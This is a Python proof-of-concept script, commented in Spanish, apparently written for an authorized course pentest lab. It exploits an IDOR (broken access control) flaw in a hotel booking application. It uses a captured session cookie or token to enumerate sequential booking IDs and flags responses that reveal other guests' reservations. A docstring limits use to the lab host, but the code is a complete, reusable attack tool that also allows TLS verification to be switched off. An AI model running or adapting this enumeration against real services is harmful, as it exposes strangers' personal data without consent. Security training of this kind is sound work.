#!/usr/bin/env python3
"""
PoC base — IDOR (Broken Access Control) en reservas de Room 404
OWASP Top 10:2025 A01 · WSTG-ATHZ-04 (IDOR) · CWE-639

Idea: si el detalle de una reserva se obtiene con un ID predecible
(ej. /booking/123) y el servidor NO verifica que la reserva pertenezca
al usuario autenticado, un atacante puede enumerar los IDs y leer las
reservas de otros huespedes.

USO (ajustar a los endpoints reales que descubras en el recon):
  1. Crea tu propia cuenta en Room 404 y autenticate.
  2. Captura con Burp/DevTools la cookie o token de tu sesion.
  3. Mira que URL devuelve el detalle de TU reserva y adapta ENDPOINT.
  4. Corre:  python3 idor_reservas_room404.py --cookie "session=..." --start 1 --end 50

NOTA DE ALCANCE: usar SOLO contra room404.iti922.tusandbox.com. No es un
ataque a datos reales: la caja es un laboratorio autorizado del curso.
"""

import argparse
import sys
import urllib3

try:
    import requests
except ImportError:
    sys.exit("Falta 'requests'. Instala con: pip install requests")

# La caja usa un cert valido de Let's Encrypt, pero si tu proxy/entorno
# da problemas de verificacion, podes desactivar la validacion para el lab.
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

BASE = "https://room404.iti922.tusandbox.com"
# >>> AJUSTA esto a la ruta real del detalle de reserva que viste en el recon <<<
ENDPOINT = "/booking/{id}"          # ej. "/api/reservations/{id}" o "/reserva?id={id}"

# Palabras que delatan que viste una reserva ajena (ajusta a lo que devuelva la app)
MARCADORES = ["huesped", "guest", "reserva", "booking", "check-in", "total", "habitacion"]


def probar_id(sesion, rid, verify_tls):
    url = BASE + ENDPOINT.format(id=rid)
    try:
        r = sesion.get(url, timeout=10, verify=verify_tls, allow_redirects=False)
    except requests.RequestException as e:
        return rid, None, f"error: {e}"

    cuerpo = r.text.lower()
    accesible = r.status_code == 200 and any(m in cuerpo for m in MARCADORES)
    etiqueta = "ACCESIBLE (posible IDOR)" if accesible else "no accesible / vacio"
    return rid, r.status_code, etiqueta


def main():
    ap = argparse.ArgumentParser(description="PoC IDOR en reservas de Room 404")
    ap.add_argument("--cookie", help="Cookie de sesion, ej: 'session=abc123'")
    ap.add_argument("--token", help="Bearer token (JWT), si la app usa Authorization")
    ap.add_argument("--start", type=int, default=1, help="ID inicial")
    ap.add_argument("--end", type=int, default=50, help="ID final")
    ap.add_argument("--insecure", action="store_true", help="No verificar TLS (solo lab)")
    args = ap.parse_args()

    sesion = requests.Session()
    sesion.headers.update({"User-Agent": "pentest-lab-room404"})
    if args.cookie:
        sesion.headers["Cookie"] = args.cookie
    if args.token:
        sesion.headers["Authorization"] = f"Bearer {args.token}"

    verify_tls = not args.insecure

    print(f"[*] Probando {ENDPOINT} con IDs {args.start}..{args.end}")
    print(f"[*] Objetivo: {BASE}\n")
    hallazgos = []
    for rid in range(args.start, args.end + 1):
        rid, code, etiqueta = probar_id(sesion, rid, verify_tls)
        print(f"  ID {rid:>4} -> HTTP {code}  {etiqueta}")
        if etiqueta.startswith("ACCESIBLE"):
            hallazgos.append(rid)

    print()
    if hallazgos:
        print(f"[!] Posible IDOR: {len(hallazgos)} reservas accesibles -> {hallazgos}")
        print("    Confirma manualmente que son de OTROS usuarios (no tuyas) y captura evidencia.")
    else:
        print("[-] No se detecto IDOR con estos marcadores/rango. Ajusta ENDPOINT/MARCADORES.")


if __name__ == "__main__":
    main()
